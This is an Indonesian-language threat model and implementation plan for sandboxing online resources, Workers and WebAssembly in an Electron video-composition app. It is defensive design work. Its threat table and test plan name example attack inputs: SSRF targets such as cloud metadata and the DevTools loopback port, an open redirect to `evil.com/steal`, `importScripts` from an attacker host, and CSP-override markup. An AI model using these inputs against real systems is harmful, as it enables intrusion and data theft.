| **1** | **Arbitrary Remote Code Execution (RCE / Untrusted Remote JS)** | Halaman mengimpor `<script src="https://allowed.cdn/evil.js">` atau domain allowlisted disusupi (supply-chain attack) / menyuntikkan payload JS dinamis yang mengeksploitasi celah renderer atau memuat gadget RCE. | `WebContentsView`, `chrome-headless-shell`, Main/IPC surface | **Critical** | **1.** Jangan mengizinkan arbitrary remote `<script>` secara langsung di *Controlled Online Mode* (JS eksternal tetap diproses via Sprint 9 Catalog / User Package / Hash-Pinned Cache). **2.** Pertahankan `sandbox: true`, `contextIsolation: true`, `nodeIntegration: false`, no `unsafe-eval`, dan IPC validation ketat. | Security E2E test memverifikasi script eksternal ditolak di online allowlist non-script (`script-src` hanya `mf-asset://` / `'self'`), `require`/`process`/`mfStudio` tetap `undefined`. |
| **2** | **SSRF & Akses Localhost / Private Network** | Komposisi mem-fetch `http://127.0.0.1:9222/json` (Chrome DevTools port!), `http://169.254.169.254/latest/meta-data/`, atau server LAN intranet `https://192.168.1.1/`, termasuk IPv4-mapped IPv6 `http://[::ffff:127.0.0.1]/`. | `networkPolicyManager`, Main Network Proxy, `@hyperframes/engine` headless Chrome | **Critical** | **1.** Wajib lewat **Main-Owned Egress Proxy** yang memblokir non-HTTPS, non-443, IP literal privat/loopback/link-local/CGNAT/ULA IPv6, dan domain internal (`.local`, `.internal`). **2.** Di Export, aktifkan jaringan terkurung (`captureProxy` + per-project allowlist) dan blokir Chrome menjangkau port loopback server lain (`answerOwnLoopbackHostOnly` + proxy). | Unit + integration test menembak IPv4/IPv6 loopback, RFC1918, `169.254.169.254`, host `localhost`, `0.0.0.0` melalui Preview & Export, semua harus ditolak `403`. |
| **3** | **DNS Rebinding** | Penyerang memiliki `rebind.evil.com` yang diizinkan User; lookup pertama (saat validasi) mengembalikan IP publik `93.184.216.34`, namun saat soket koneksi dibuat (TTL=0), DNS menjawab `127.0.0.1`. | Main Network Proxy / Electron network stack | **High** | Resolusi DNS dilakukan **sekali di Main Egress Proxy**, memvalidasi **seluruh** record IP hasil lookup adalah IPv4 publik, lalu menghubungkan soket TCP langsung ke **alamat IP numeric tersebut** (meniru pola `resolvePublicAddress()` + `connect({ host: ip })` di `publicNetwork.js`), dengan `SNI`/`Host` tetap ke domain target (PINNED CONNECTION — mencegah TOCTOU DNS kedua!). | Mock DNS test di Main Egress Proxy yang menyimulasikan perubahan jawaban DNS setelah query pertama atau kombinasi record publik + `127.0.0.1`, harus ditolak sebelum TCP handshake. |
| **4** | **Redirect Bypass** | Halaman meminta URL di domain allowlisted (`https://trusted.com/redirect?url=https://evil.com/steal` atau `Location: http://127.0.0.1:8080/secret`). | `networkPolicyManager.ts`, Main Egress Proxy, Puppeteer headless Chrome | **High** | Proxy / `webRequest` wajib menggunakan `redirect: "manual"` / `onBeforeRedirect` + mengevaluasi **setiap target `Location` header terhadap skema HTTPS + exact allowlist + blokir IP privat + cap hop maks 3** sebelum hop berikutnya dikirim. | Integration test HTTP 301/302/307 ke domain non-allowlisted, `http://`, `file://`, dan `http://127.0.0.1`, diverifikasi gagal `403` dan tercatat pelanggarannya. |
| **5** | **Malicious External Scripts & MIME Confusion** | Domain gambar/JSON di-allowlist namun mengembalikan HTML/JS (`text/javascript` atau polyglot tanpa `X-Content-Type-Options`) yang dimuat lewat `<script src>` atau Worker jika CORS/CSP longgar. | `assetProtocolCore.ts`, `WebContentsView`, Main Egress Proxy | **High** | **1.** Terapkan **Resource-Type Allowlist Enforcement**: domain kategori `image`/`font`/`json` **tidak bisa** merespons ke `resourceType === "script"` / `worker`! **2.** Proxy menegakkan strict `Content-Type` allowlist per resource category + menyuntikkan `X-Content-Type-Options: nosniff`. | Security test menyajikan respons `application/javascript` dari endpoint gambar allowlisted dan mencoba eksekusi di `<script>` / `Worker`, harus diblokir CSP + proxy. |
| **6** | **Worker Privilege Escalation / Scope Escape** | Dedicated `Worker` mencoba `importScripts('https://evil.com/x.js')`, `fetch('http://127.0.0.1:...')`, `eval(...)`, atau `SharedWorker` membocorkan data antar sesi. | `WebContentsView`, `fileServer.js`, `chrome-headless-shell` | **High** | **1.** HTTP response untuk **semua file `.js`/`.mjs`** (bukan hanya `index.html`) wajib membawa header HTTP `Content-Security-Policy` yang identik (no `'unsafe-eval'`, `connect-src` terbatas). **2.** Seluruh request Worker tetap melewati Egress Proxy/webRequest partition yang sama. **3.** `SharedWorker` dan `ServiceWorker` tetap diblokir. | E2E security test Worker mencoba `eval()`, `importScripts('https://blocked.test')`, dan `fetch('http://127.0.0.1')` di Preview **dan** di Export, semuanya wajib gagal. |
| **7** | **Resource Exhaustion (Network Flood / Infinite Stream / Large File)** | Halaman membuka ribuan request berulang ke domain allowlisted atau men-download stream video/JSON 2 GB di background. | Main Egress Proxy, Disk Cache, `WebContentsView` memory | **High** | Terapkan batasan ketat di Main Egress Proxy: (a) Max bytes per response (misal 25 MB) + total per-session online byte cap (misal 150 MB); (b) Max concurrent connections per session (misal 16) + per-minute rate cap; (c) Request timeout (misal 15 detik); (d) Abort seluruh request aktif begitu sesi ditutup / render dibatalkan. | Unit + load test terhadap server lambat (`drip feed`), respons raksasa (`Content-Length` palsu / chunked > cap), dan loop `fetch()` massal. |
| **8** | **WebAssembly Memory Exhaustion & Malicious Binary** | Modul `.wasm` mengalokasikan linear memory >4 GB atau infinite loop `while(1)` yang membuat renderer/Chrome OOM atau membeku tanpa mati saat render dibatalkan. | `WebContentsView`, `chrome-headless-shell`, `RenderWorkerHost` | **High** | **1.** Hanya izinkan `.wasm` lokal (hash/magic-byte `\0asm` terverifikasi, ukuran file dibatasi misal <=25 MB). **2.** Jangan aktifkan WASM Threads / `SharedArrayBuffer`. **3.** Di Export, andalkan `RenderWorkerHost` heartbeat/capture stall watchdog + Windows process-tree hard kill (`taskkill /T /F`). **4.** Di Preview, pantau crash `render-process-gone` agar UI pulih anggun. | E2E stress test modul `.wasm` mencoba alokasi OOM (4 GB) dan infinite loop saat Export -> watchdog wajib memicu cleanup dengan `0` orphan process dan memulihkan aplikasi. |
| **9** | **CSP Bypass (Author Meta / SVG Script / `blob:` / Dynamic Import)** | File HTML menyertakan `<meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-eval'">`, atau menyisipkan `<svg><script>`, `data:` URL script, `blob:` script. | `assetProtocolCore.ts`, `hyperFramesProducerAdapter.ts`, `dependencyScanner.ts` | **Critical** | **1.** Tetap strip seluruh author CSP `<meta>` tag di Preview (`stripAuthorCspMetaTags`) & Export (`enforceExportRuntimeCspInHtml`). **2.** **Jangan izinkan** `blob:` maupun `data:` pada `script-src` atau `script-src` external wildcard. **3.** Di Export, sajikan HTTP CSP header langsung via server/proxy lokal agar Worker tidak luput dari `<meta>` CSP. | Unit test & E2E (`sprint9` `E2E-6` diperluas ke `blob:` script & Worker CSP header) memastikan author CSP ditimpa dan `eval`/`blob:` script gagal. |
| **10** | **Cross-Project Data Leakage** | Izin domain allowlist atau cache response online (auth header / private token URL) dari Project A terbaca oleh Project B, atau ikut terbawa saat `.mfproj` di-save. | `ProjectWorkspaceManager`, `previewContainerManager`, Main Cache/Proxy | **Medium–High** | **1.** Partisi Preview ephemeral `preview-${sessionId}` dengan `{ cache: false }` (sudah ada). **2.** Cache response online diisolasi per `projectId` / `sessionId` (atau hanya cache resource publik anonim tanpa `Cookie`/`Authorization`). **3.** Hapus cache online ephemeral saat project ditutup; **jangan simpan credentials/headers/tokens ke `.mfproj`**. | E2E test membuka Project A dengan allowlist `a.example`, menutup/ganti ke Project B tanpa allowlist -> request ke `a.example` di Project B wajib `403`. |
| **11** | **Unauthorized IPC Access & Allowlist Tampering** | Kode komposisi di `WebContentsView` mencoba memanggil IPC `studio:*` untuk menyetujui domainnya sendiri tanpa consent pengguna, atau forged sender memanggil `setDomainAllowlist`. | `studioIpcHandler.ts`, `studioPreload.cts` | **Critical** | **1.** `WebContentsView` tidak pernah memuat `studioPreload.cts` dan tidak punya `mfStudio`. **2.** Seluruh IPC mutasi allowlist wajib melewati `assertAuthorizedStudioSender(event, studioContents, studioOrigin)` + konfirmasi modal eksplisit User di Studio UI. **3.** Validasi schema ketat di Main sebelum menyimpan domain. | Test negatif security di E2E membuktikan `WebContentsView` tidak bisa mengakses IPC maupun mem-forge persetujuan domain. |
| **12** | **Insecure HTTPS / MITM / Proxy Misconfiguration** | Koneksi ke domain allowlisted menggunakan sertifikat TLS kadaluarsa/self-signed, atau environment `HTTP_PROXY` host dimanipulasi ke endpoint lokal. | Main Egress Proxy / Electron `session` | **Medium** | Wajib verifikasi sertifikat TLS standar (`rejectUnauthorized: true`, tolak error sertifikat di Preview & Proxy), blokir downgrade HTTP, dan validasi upstream proxy jika ada terhadap SSRF loopback (atau nonaktifkan upstream proxy arbitrer dari input komposisi). | Unit/integration test koneksi ke HTTPS self-signed / expired certificate harus gagal terblokir (`CERT_*` error, no bypass). |

---

## 10. Compatibility Matrix

Status klasifikasi didasarkan pada arsitektur nyata di kode Sprint 9 dan analisis kesenjangan Sprint 10:

| Fitur / Kapabilitas | Status Sprint 9 (Saat Ini) | Target Sprint 10 (Dengan Mitigasi Arsitektur) | Kategori Sprint 10 | Catatan Teknis & Persyaratan Parity |
| :--- | :--- | :--- | :--- | :--- |
| **Local HTML** | Didukung penuh (`mf-asset://` & staging Export) | Didukung penuh | **Supported** | Stripping author CSP & injeksi strict CSP harus tetap sama di Preview dan Export. |
| **Local JavaScript** | Didukung penuh (UMD/ESM tanpa `'unsafe-eval'`) | Didukung penuh | **Supported** | Wajib scan AST untuk traversal/`eval`/network hints; file `.js`/`.mjs` mendapat header CSP. |
| **Local CSS** | Didukung penuh (`@import`, `url()` relatif) | Didukung penuh | **Supported** | Tetap tunduk pada containment di dalam `stageDir`. |
| **External JavaScript (CDN Lib)** | Didukung lewat **Offline Localization** (Bundled Catalog / On-Demand SHA-256 / User Attach) | Tetap lewat Offline Localization & Hash-Pinned Cache; **eksekusi arbitrary remote `<script>` online ditolak** | **Supported with limitations** | Tidak boleh memanggil `https://` arbitrary JS saat render Export karena risiko RCE & non-determinisme. |
| **External CSS (e.g. Google Fonts CSS)** | Diblokir (`EXTERNAL_NETWORK_DISALLOWED`) | Diizinkan lewat Allowlist domain + type `stylesheet`, disarankan di-snapshot saat Export | **Supported with limitations** | `@import` atau `url()` di dalam CSS eksternal tetap wajib mengarah ke domain allowlisted (misal `fonts.gstatic.com`) atau gagal blokir. |
| **External Images** | Diblokir (`EXTERNAL_NETWORK_DISALLOWED`) | Diizinkan lewat Allowlist domain + type `image` + MIME/size guard | **Supported with limitations** | Gambar tanpa CORS `Access-Control-Allow-Origin` hanya aman di `<img>`/`CSS`, akan men-taint `<canvas>` (`ctx.getImageData`/WebGL). Export sebaiknya mem-freeze snapshot byte gambar agar tidak berubah antar frame. |
| **External Fonts** | Diblokir (`EXTERNAL_FONT_DISALLOWED`) | Diizinkan lewat Allowlist domain + type `font` + tunggu `document.fonts.ready` | **Supported with limitations** | Hinting/rasterisasi antara Electron GPU Preview & `chrome-headless-shell` (`--font-render-hinting=none`) dapat menghasilkan selisih subpixel minor (perlu dicek via Parity Gate). |
| **Web Worker (Dedicated)** | URL/script lokal di-scan; **diblokir di runtime** (tiada `worker-src` di CSP) | Worker **lokal** diizinkan (`worker-src` + HTTP CSP header pada `.js`/`.mjs`) | **Supported with limitations** | Worker tidak boleh memakai `SharedArrayBuffer`, remote `importScripts`, atau timer asinkron tak tersinkron `seek(t)`. Seek timeline harus menunggu `Promise` jika bergantung pada Worker. |
| **SharedWorker** | AST dideteksi sebagai `worker`, diblokir CSP | Tetap dinonaktifkan / tidak didukung untuk komposisi Export deterministik | **Not supported** | State persisten lintas-konteks dan isolasi browser pool tidak cocok dengan kontrak determinisme Export. |
| **WebAssembly (`.wasm`)** | Diblokir (`UNSUPPORTED_WASM_SPRINT9`), tidak ada `.wasm` MIME | `.wasm` **lokal** (single-threaded, `'wasm-unsafe-eval'`, `application/wasm`, magic-byte + size cap) | **Supported with limitations** | Membutuhkan proxy/MIME wrapper di sisi Export karena `fileServer.js` `@hyperframes/engine@0.9.93` belum memetakan `.wasm`. `.wasm` remote tak ter-hash dan WASM threads (`SharedArrayBuffer`) tidak didukung. |
| **`fetch()`** | Lokal JSON/aset relatif di `mf-asset://` & `fileServer` didukung; remote ditolak | Lokal didukung; remote `fetch()` GET hanya ke domain Allowlist + tipe `connect_json` / asset + size cap | **Supported with limitations** | Hanya `GET`/`HEAD` (tolak `POST`/`PUT`/`DELETE`/exfiltration); respons dinamis berisiko memutus parity Export kecuali di-record/snapshot pada saat arm-render atau memicu `Parity Gate`. |
| **Dynamic `import()`** | Lokal relatif didukung bila statis terresolusi; ekspresi dinamis menghasilkan warning `UNRESOLVED_DYNAMIC_DEPENDENCY`; remote URL ditolak | Lokal relatif didukung; remote `import()` ditolak kecuali teresolusi via Sprint 9 offline catalog/lockfile | **Supported with limitations** | Eksekusi modul remote via dynamic `import()` ekivalen dengan remote code execution; wajib dibatasi. |
| **Animation Timing** | Timeline GSAP/HyperFrames (`__hf` / `__timelines.main`) sinkron per `seek(t)`; WebGL/Pixi memerlukan Parity Gate | Tetap mengandalkan seek deterministik; komposisi dengan async fetch/Worker/WASM wajib siap `Promise`-based pada `seek(t)` | **Supported with limitations** | `setInterval` / `setTimeout` / `Date.now()` / network latency di dalam animasi tetap **tidak** bisa dijamin deterministik antara Preview dan Export. |

---

## 11. Architecture Gap Analysis

Membandingkan kondisi codebase Sprint 9 dengan kebutuhan target Sprint 10:

1. **Network Enforcement Gap (Preview vs Export):**
   - **Saat ini:** Preview memakai `Electron.Session.webRequest` (`networkPolicyManager.ts`); Export memakai `@hyperframes/engine` di mana `PRODUCER_RESTRICT_PAGE_NETWORK` default `false` (`config.js:473`), dan proxy internal `captureProxy.js` tidak mendukung *domain allowlist*.
   - **Gap:** Tidak ada **Shared Policy & Egress Enforcer** yang menegakkan aturan allowlist domain + blokir SSRF/DNS rebinding secara identik pada Preview *dan* Export.
2. **Worker & WASM Security Header Gap:**
   - **Saat ini:** `assetProtocolCore.ts:413` hanya menempelkan header HTTP CSP pada entry `.html`; `hyperFramesProducerAdapter.ts:86` hanya menyisipkan `<meta>` CSP di `index.html`; `fileServer.js` HyperFrames menyajikan JS/asset tanpa HTTP CSP dan menyajikan `.wasm` sebagai `application/octet-stream`.
   - **Gap:** Jika Worker atau WASM diaktifkan tanpa HTTP header CSP di file `.js`/`.mjs` dan tanpa perbaikan `Content-Type: application/wasm` pada jalur Export, Export akan gagal (`instantiateStreaming` TypeError) atau mengalami **celah keamanan Worker CSP bypass**.
3. **Persistence Schema & UI UX Gap:**
   - **Saat ini:** `MfProjManifestV1` (`projectContracts.ts`) hanya menyimpan `fileSha256ByRelPath`, `exportSettings`, dan `.mf-deps/deps.lock.json`, belum memiliki field `runtimeProfile` atau `externalAllowlist`.
   - **Gap:** Belum ada model penyimpanan izin domain per project, belum ada UI persetujuan izin domain eksternal ("Allowlist Manager"), serta belum ada banner/indikator jelas bahwa *"Controlled Online Preview aktif — domain terizinkan dapat diakses saat Preview, namun Export mengandalkan Parity/Snapshot agar deterministik"*.
4. **Permissions Boundary Gap:**
   - **Saat ini:** `PreviewContainerManager` belum men-set `setPermissionRequestHandler` / `setPermissionCheckHandler` pada `previewSession`.
   - **Gap:** Begitu origin HTTPS atau fitur runtime lanjutan dibuka di `WebContentsView`, handler permission default-deny mutlak perlu dipasang.
5. **Runtime Readiness & Reproducibility Gap:**
   - **Saat ini:** `compositionParityVerifier.ts` sudah membandingkan frame Preview vs Export, namun baru mengikat `sourceContentSha256` dan `depsLockSha256`.
   - **Gap:** Belum ada pengikatan terhadap konfigurasi allowlist (`allowlistDigestSha256`), belum ada mekanisme **Offline Snapshot / Freeze** untuk resource online pasif saat antrean batch Export panjang (misal 100 job).

---

## 12. Proposed Target Architecture

Target arsitektur yang direkomendasikan mengonsolidasikan **Security Policy Engine**, **Main-Process Egress Gateway**, dan **Dual-Side Header/MIME Enforcement** tanpa mengubah alur inti Sprint 1–9 (`RenderQueueManager`, `BatchRenderOrchestrator`, `.mf-deps/` lockfile).

```mermaid
flowchart TD
  ProjectCfg["Project Runtime Policy & Domain Allowlist (Main-Owned)"] --> PolicyEval["Shared EgressPolicyEngine (URL + Scheme + ResourceType + PrivateIP/DNS Guard)"]
  UIStudio["Studio UI (Allowlist Prompt & Mode Indicator)"] -->|Authorized IPC| ProjectCfg

  PolicyEval --> PreviewWebReq["Preview webRequest Hook + Redirect Guard"]
  PolicyEval --> ProxyCore["Main Loopback Filtering & Snapshot Proxy (127.0.0.1:ephemeral)"]

  PreviewWebReq -->|HTTPS Allowed| ProxyCore
  PreviewView["Preview WebContentsView (mf-asset://sessionId, Permission=DenyAll)"] -->|Local| AssetProto["assetProtocolCore (+ .wasm MIME + Worker HTTP CSP)"]
  PreviewView -->|Allowlisted HTTPS via Net/Protocol| PreviewWebReq

  ExportStage["Export Stage & Parity Verifier"] -->|Wraps HyperFrames fileServer| ExportProxy["Local HTTP Adapter Proxy (Inject HTTP CSP on all docs/workers + .wasm MIME)"]
  ExportProxy --> ChromeShell["chrome-headless-shell (Forced --proxy-server=ProxyCore + --host-resolver / DNS pinned)"]
  ProxyCore -->|Snapshot Cache during Batch Export| ExportProxy
```

### Prinsip Desain Target:
1. **Single Policy Engine (`ExternalAccessPolicy` di `src/main/security/`):**
   - Mengevaluasi setiap URL eksternal dengan tuple `(url, resourceType, initiator, projectAllowlist)`.
   - Default-deny untuk seluruh `https:` yang tidak ada di allowlist project aktif, seluruh `http:`, `ws:`, `wss:`, `file:`, `ftp:`, IP privat/loopback, dan `script` eksternal tak diizinkan.
2. **Main-Process Filtering & Snapshot Proxy (Anti-DNS-Rebinding + Deterministic Export):**
   - Proxy HTTP/HTTPS CONNECT lokal (berjalan di Main Process atau Worker dengan policy ter-injeksi) menjadi satu-satunya gerbang keluar internet untuk **baik Preview (`previewSession.setProxy(...)` / custom fetch handler) maupun Export (`--proxy-server` pada `chrome-headless-shell`)**.
   - Melakukan resolusi DNS sekali, memvalidasi **seluruh IP jawaban bukan privat/loopback/reserved**, lalu mengunci koneksi TCP ke IP tervalidasi (*eliminasi DNS rebinding*).
   - Menegakkan batas ukuran byte, timeout, `redirect: "manual"`, validasi `Content-Type` vs `resourceType`, serta **merekam snapshot byte sementara (Read-Through Cache terisolasi per sesi/batch)** agar Export membaca asset online yang konsisten dengan Preview!
3. **Export HTTP Server Wrapper (Untuk Worker CSP & `.wasm` MIME):**
   - Selama `@hyperframes/engine@0.9.93` membatasi `MIME_TYPES` dan tidak menyisipkan HTTP CSP pada `.js`/`.wasm`, MF Motion Gen dapat meletakkan **thin local HTTP adapter proxy** atau mem-patch response wrapper di depan `chrome-headless-shell` (via proxy rule / port loopback atau request interception di adapter), memastikan:
     - Semua `.wasm` mendapat `Content-Type: application/wasm`.
     - Semua `.html`, `.js`, `.mjs` mendapat HTTP header `Content-Security-Policy` konsisten (termasuk `worker-src` dan `'wasm-unsafe-eval'` sesuai profil komposisi).

---

## 13. Implementation Roadmap

Implementasi **tidak boleh dilakukan sekaligus**. Pembagian fase paling aman berdasarkan rasio manfaat produk terhadap risiko keamanan & kompleksitas:

### Fase 10A — Controlled External Domain Allowlist & Passive Online Preview (Prioritas Tertinggi)
- **Fokus:** Mendukung font eksternal, CSS eksternal, gambar/media HTTPS, dan JSON `fetch()` pasif ke domain yang disetujui eksplisit oleh User per project — tetap menolak remote `<script>` (JS library tetap pakai jalur Sprint 9 Bundled/Catalog/User Attach).
- **Komponen / File yang Perlu Diubah / Dibuat:**
  - *Baru:* `src/shared/runtimePolicyContracts.ts` (kontrak Allowlist & Policy), `src/main/security/egressPolicyEngine.ts`, `src/main/security/egressFilteringProxy.ts`.
  - *Ubah:* `src/shared/projectContracts.ts` & `src/main/project/projectArchiveService.ts` (persistensi allowlist project), `src/main/security/networkPolicyManager.ts`, `src/main/preview/previewContainerManager.ts` (set default-deny `setPermissionRequestHandler` & proxy session), `src/main/validation/hostPreflightValidator.ts` & `dependencyScanner.ts` (izinkan URL allowlisted pada mode online), `src/main/ipc/studioIpcHandler.ts`, `src/renderer/` (UI manajemen allowlist & status bar mode online).
- **Estimasi Kompleksitas:** Tinggi (Fokus berat pada DNS/SSRF/redirect proxy testing dan persistensi schema).
- **Risiko Utama:** DNS rebinding, redirect leak ke loopback, gambar cross-origin men-taint canvas.

### Fase 10B — Local Dedicated Web Worker Support + Parity Integration
- **Fokus:** Mengizinkan Dedicated `Worker` berbasis berkas lokal (`./worker.js` / `.mjs`), menegakkan HTTP CSP header pada worker script baik di Preview maupun Export, serta menyempurnakan readiness check `seek(t)` asinkron. (`SharedWorker` dan `ServiceWorker` tetap diblokir).
- **Komponen / File:**
  - *Ubah:* `src/main/security/assetProtocolCore.ts` (kirim HTTP CSP untuk `.js`/`.mjs` + direktif `worker-src`), `src/main/validation/dependencyScanner.ts` (izinkan `new Worker('./...')` statis lokal, tetap warning/block dinamis & eksternal), `src/worker/adapters/hyperFramesProducerAdapter.ts` (wrapper proxy HTTP lokal untuk menyuntikkan HTTP CSP ke response `.js`/`.mjs` di Export), `src/main/verification/compositionParityVerifier.ts`.
- **Estimasi Kompleksitas:** Sedang.
- **Risiko Utama:** Timer internal worker yang tidak mengikuti `seek(t)` sehingga gagal parity.

### Fase 10C — Local WebAssembly (`.wasm`) Support
- **Fokus:** Mendukung komposisi lokal yang memuat modul `.wasm` (mis. shader/physics/Lottie-WASM/image decoder) dengan ukuran terikat & single-threaded (`'wasm-unsafe-eval'`, `application/wasm`).
- **Komponen / File:**
  - *Ubah:* `src/main/security/assetProtocolCore.ts` (tambah `.wasm`: `application/wasm` + validasi magic header `\0asm` + `'wasm-unsafe-eval'` opt-in policy + batas ukuran), `src/main/validation/dependencyScanner.ts` (cabut hard block lokal `.wasm`, tetap blok remote `.wasm`), `src/worker/adapters/hyperFramesProducerAdapter.ts` (MIME `application/wasm` pada Export HTTP adapter), `src/main/render/renderWorkerHost.ts` (verifikasi watchdog atas OOM/hang WASM).
- **Estimasi Kompleksitas:** Sedang–Tinggi.
- **Risiko Utama:** `WebAssembly.Memory` OOM spike & ketidaktersediaan `.wasm` MIME langsung di `fileServer.js` HyperFrames tanpa adapter proxy.

### Fase 10D (Opsional / Backlog Lanjut) — Online Snapshot Materialization & Parity Gate v2
- **Fokus:** Membekukan aset pasif eksternal (`font`/`image`/`json`) saat *arm-render* ke snapshot sementara untuk menjamin parity 100% di Batch Queue hingga 100 job, serta mengikat `allowlistDigestSha256` ke `CompositionParityVerifier`.
- **Estimasi Kompleksitas:** Sedang.

---

## 14. Testing Strategy

1. **Unit Tests (Node `--test`):**
   - `egressPolicyEngine.test.mjs`: validasi hostname punycode/IDN, port `443` vs non-443, penolakan `http:`, `ws:`, IPv4/IPv6 privat, loopback, CGNAT, wildcard rejection, granular resource-type matching.
   - `dnsRebindingGuard.test.mjs`: simulasi resolver DNS mengembalikan campuran IP publik + `127.0.0.1` atau berubah di koneksi kedua.
   - `workerAndWasmPolicy.test.mjs`: uji `evaluateAssetProtocolRequest()` mengirim HTTP CSP header di `.js`/`.mjs`, `application/wasm` hanya untuk magic bytes `\0asm`, penolakan `SharedWorker` & ServiceWorker.
2. **Electron Security & Integration E2E Tests:**
   - **SSRF & Redirect Chain E2E:** Server HTTPS/HTTP tiruan lokal melakukan 302 redirect dari host allowlisted ke `http://127.0.0.1:<port>`, `http://169.254.169.254`, atau `https://blocked.test` -> diverifikasi gagal `403` baik di Preview **maupun** Export `chrome-headless-shell`.
   - **Worker CSP & Escape E2E:** Komposisi dengan Dedicated Worker mencoba `eval()`, `importScripts("https://unlisted.test/x.js")`, dan `fetch("http://127.0.0.1:9222")` di Preview dan Export -> semua diblokir.
   - **Cross-Project Isolation E2E:** Buka Project A (allowlist `assets.example`), ganti ke Project B -> request ke `assets.example` diblokir + cache tidak bocor.
   - **WASM Watchdog & OOM E2E:** Komposisi `.wasm` dengan infinite loop & alokasi memori besar dihentikan bersih oleh `RenderWorkerHost` watchdog dengan `0` proses anak tersisa.
3. **Preview–Export Parity E2E Tests:**
   - Komposisi dengan **Google Font / font HTTPS lokal-snapshot**, **gambar eksternal ber-CORS**, **Dedicated Worker**, dan **WASM canvas animation** dirender dan diukur oleh `visualParity.ts` (first/middle/last/backward seek) memenuhi ambang `APPROVED_REFERENCE_THRESHOLDS_1280X720_SDR`.

---

## 15. Acceptance Criteria

### Fase 10A (Allowlist & Controlled Online Preview)
- Domain di luar allowlist project diblokir default-deny di Preview *dan* Export dengan pesan jelas dan event keamanan tercatat.
- Seluruh host privat (`127.0.0.0/8`, RFC1918, link-local `169.254.169.254`, IPv6 loopback/ULA), port non-443, dan DNS rebinding ditolak di level soket proxy.
- Redirect lintas host ke domain tak terizinkan dibatalkan seketika pada semua hop.
- Remote `<script>` eksternal tetap ditolak di mode online dan diselesaikan lewat jalur aman Sprint 9.
- Izin domain terisolasi ketat per project dan tidak bocor setelah penutupan project / sesi.

### Fase 10B (Worker Runtime)
- Dedicated `Worker` lokal berjalan di Preview & Export dengan HTTP header CSP aktif (`worker-src` + `connect-src` + tanpa `'unsafe-eval'`).
- `SharedWorker` dan `ServiceWorker` tetap diblokir dengan pesan diagnostik eksplisit ke pengguna.
- Frame rendering deterministik terjaga pada test *seek* maju/mundur untuk animasi yang didorong oleh `Promise` Worker.

### Fase 10C (WebAssembly Runtime)
- File `.wasm` lokal dengan magic header valid disajikan sebagai `application/wasm` baik di Preview (`mf-asset://`) maupun di Export.
- Eksekusi WASM berjalan dengan `'wasm-unsafe-eval'` tanpa membuka `'unsafe-eval'` JS.
- File `.wasm` melebihi batas ukuran atau memicu loop tak terbatas gagal dengan anggun dan `0` proses yatim setelah timeout/pembatalan.

---

## 16. Open Technical Questions

1. **Strategi Export Wrapper vs Patch `@hyperframes/engine`:**  
   Apakah tim lebih memilih **thin MF HTTP Reverse Proxy** di dalam `HyperFramesProducerAdapter` untuk menyuntikkan MIME `application/wasm` + HTTP CSP headers untuk `.js`/`.mjs` (menjaga dependency `@hyperframes/engine@0.9.93` murni untouched), atau meminta patch upstream HyperFrames? *(Proxy wrapper di adapter mempertahankan kontrol penuh tanpa fork package).*
2. **Skema Electron `proxyRules` vs Custom Protocol Bridge pada `WebContentsView`:**  
   Pada `previewSession` (`session.fromPartition`), `setProxy()` untuk `https://` berinteraksi paling mulus dengan Main Egress Proxy (mendukung TLS + DNS pinning tanpa merusak sertifikat), **perlu POC singkat** di Windows Electron 45 untuk memastikan `setProxy({ proxyRules: 'https=127.0.0.1:...' })` + `proxyBypassRules` tidak memblokir protokol custom `mf-asset://`.
3. **Tainted `<canvas>` / WebGL dari Gambar Eksternal Non-CORS:**  
   Bagaimana UX harus merespons bila pengguna mengizinkan domain gambar HTTPS yang server-nya tidak mengirim header `Access-Control-Allow-Origin` saat dipakai di `<canvas>` / `Three.js`? *(Rekomendasi: tampilkan warning khusus & jangan memalsukan header CORS di proxy kecuali ada persetujuan eksplisit atau snapshot lokal).*
4. **Kapasitas & Lifecycle Cache Online Proxy saat Batch 100 Komposisi:**  
   Berapa TTL dan batas ukuran disk maksimum untuk snapshot resource online saat user menjalankan Batch Render 100 komposisi di antrean kapasitas `48`?

---

## 17. PO Decisions Required

Sebelum implementasi Sprint 10 dimulai, Product Owner perlu memutuskan **6 poin kebijakan produk & keamanan** berikut:

1. **Kebijakan Remote JavaScript di Mode Online:**  
   Apakah PO menyetujui bahwa **eksekusi `<script src="https://...">` / ESM import remote arbitrer tetap dilarang saat Online Preview & Export** (tetap melalui katalog/on-demand/user package lokal Sprint 9), sehingga *Controlled Domain Allowlist* Sprint 10 difokuskan khusus pada **CSS, Web Font, Gambar/Media, dan API/JSON pasif**? *(Rekomendasi kuat: Ya — melarang remote arbitrer `<script>` memangkas risiko RCE dan non-determinisme secara drastis).*
2. **Skema `.mfproj` & Portabilitas Allowlist:**  
   Apakah allowlist domain eksternal harus disimpan ke dalam berkas `.mfproj` (`schemaVersion: 2` atau field opsional backward-compatible `v1`), dan saat User membuka `.mfproj` kiriman pihak ketiga, apakah aplikasi wajib **meminta konfirmasi ulang izin domain** sebelum Preview otomatis terhubung ke internet? *(Rekomendasi kuat: Ya, wajib re-prompt consent saat membuka `.mfproj` dengan allowlist).*
3. **Kebijakan Konsistensi Export untuk Online Assets:**  
   Saat Export video dari komposisi yang memakai URL online berizin (mis. Google Fonts atau JSON), apakah Export **diwajibkan membekukan/men-snapshot respons saat awal render** agar deterministik di seluruh frame & batch, atau tetap mengizinkan live fetch dengan label *"Export Not Guaranteed Identical"*? *(Rekomendasi: Snapshot/Freeze untuk font, gambar, media; parity warning jika JSON `fetch()` dinamis).*
4. **Dukungan `SharedWorker` & WASM Multi-Threading (`SharedArrayBuffer`):**  
   Apakah PO menyetujui untuk menyatakan **`SharedWorker` dan WASM Threads/SharedArrayBuffer sebagai `Not Supported` pada Sprint 10** dan hanya berfokus pada **Dedicated `Worker` lokal** + **single-threaded `.wasm` lokal**?
5. **Batas Resource Limit Default Sprint 10:**  
   Apakah PO menyetujui batas aman awal berikut: maks **25 MB** per file `.wasm` / aset online, total **150 MB** kuota unduhan online per sesi preview, timeout request **15 detik**, dan maks **3 redirect hops**?
6. **Prioritas Urutan Eksekusi:**  
   Apakah PO menyetujui urutan bertahap **10A (Allowlist + Passive Online Preview) -> 10B (Dedicated Local Worker + Worker HTTP CSP) -> 10C (Local WASM)** dengan *security & parity gate* di akhir tiap sub-fase?
